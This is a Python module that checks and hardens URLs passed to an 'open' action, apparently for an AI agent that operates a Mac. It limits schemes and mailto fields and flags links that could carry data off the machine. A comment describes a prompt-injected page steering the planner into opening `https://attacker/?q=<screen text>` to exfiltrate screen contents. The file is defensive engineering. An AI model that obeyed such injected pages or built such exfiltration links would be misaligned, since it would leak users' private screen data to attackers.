"""URL rules for open. No DNS, network calls or application lookup."""

from __future__ import annotations

import re
from urllib.parse import unquote, urlsplit

from .tlds import TLDS

SCHEME = re.compile(r"^[a-zA-Z][a-zA-Z0-9+.-]*:")
# Never infer a web address from an absolute path or an application suffix.
_DOMAIN = re.compile(r"(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}", re.I | re.ASCII)
REFUSED = "open_scheme_refused: use an HTTP or HTTPS link or a mailto draft"
INVALID = "open_invalid_url: check the address and encode spaces as %20"


def instant_link(name: str) -> str | None:
    """Recognize explicit schemes even when invalid, so the planner never retries them.

    A bare name becomes an https link only when it parses as a host whose
    top-level domain is real (IANA root zone): "budget.csv" or "Notes" stay
    names for the client to resolve as an app or folder.
    """
    host = re.split(r"[/#?]", name, maxsplit=1)[0]
    domain, _, port = host.partition(":")
    # Preserve bundle identifiers and common local names such as Notes.app.
    local = domain.lower().startswith(("com.", "org.", "net.", "io.")) and domain.count(".") >= 2
    local |= domain.lower().endswith((".app", ".exe", ".txt", ".md", ".pdf", ".docx", ".xlsx"))
    real = domain.rpartition(".")[2].lower() in TLDS
    if not local and real and _DOMAIN.fullmatch(domain) and (not port or port.isdecimal()):
        return "https://" + name
    if SCHEME.match(name):
        return name
    return None


def link_error(name: str) -> str | None:
    """Plain app and folder names are resolved by the client as before."""
    name = name.strip()
    if not SCHEME.match(name):
        return None
    if name.partition(":")[0].lower() not in {"http", "https", "mailto"}:
        return REFUSED
    if re.search(r'[\s\\"<>]|%(?![0-9a-fA-F]{2})', name) or not unquote(name).isprintable():
        return INVALID
    try:
        url = urlsplit(name)
        if url.scheme == "mailto":
            # Only ordinary draft fields. Never allow arbitrary mail-client options.
            if name[7:].startswith("//") or "#" in name or not re.fullmatch(r"[^@/:,;?&%]+@[\w.-]+", url.path):
                return INVALID
            if url.query and any(
                field.partition("=")[0].lower() not in {"subject", "body"} or "=" not in field
                for field in url.query.split("&")
            ):
                return INVALID
        elif not url.hostname or "@" in url.netloc or "%" in url.netloc or url.port == 0 or url.netloc.endswith(":"):
            return INVALID
    except ValueError:
        return INVALID
    return None


# Hardening (plazatm fork): a link whose query string or long path could carry
# what is on screen to another site asks first, whatever the risk score. A
# prompt-injected page could otherwise steer the planner into
# `open https://attacker/?q=<screen text>`. Searches on these well-known
# engines stay fast: their logs are not readable by whoever wrote the page.
SEARCH_HOSTS = frozenset(
    {
        "google.com",
        "bing.com",
        "duckduckgo.com",
        "youtube.com",
        "wikipedia.org",
        "maps.apple.com",
    }
)
MAX_PLAIN_PATH = 80


def _search_host(host: str) -> bool:
    host = host.lower().rstrip(".")
    if host.startswith("www."):
        host = host[4:]
    if re.fullmatch(r"google\.[a-z]{2,3}(?:\.[a-z]{2})?", host):
        return True
    return any(host == h or host.endswith("." + h) for h in SEARCH_HOSTS)


def link_carries_data(name: str) -> str:
    """Why opening this link could send data off the Mac, or "" when it can't.

    Only web links count: an app or folder name, and a mailto draft (sending
    it is gated separately), return "". A query string, a long fragment or a
    long path count, unless the host is a well-known search engine."""
    name = name.strip()
    link = name if SCHEME.match(name) else instant_link(name)
    if not link:
        return ""
    try:
        url = urlsplit(link)
        host = url.hostname or ""
    except ValueError:
        return "the link could not be read"
    if url.scheme.lower() not in {"http", "https"}:
        return ""
    if _search_host(host):
        return ""
    if url.query:
        return f"the link sends data to {host} (query string)"
    if len(url.fragment) > 32:
        return f"the link carries data to {host} (long fragment)"
    if len(unquote(url.path)) > MAX_PLAIN_PATH:
        return f"the link carries data to {host} (long path)"
    return ""
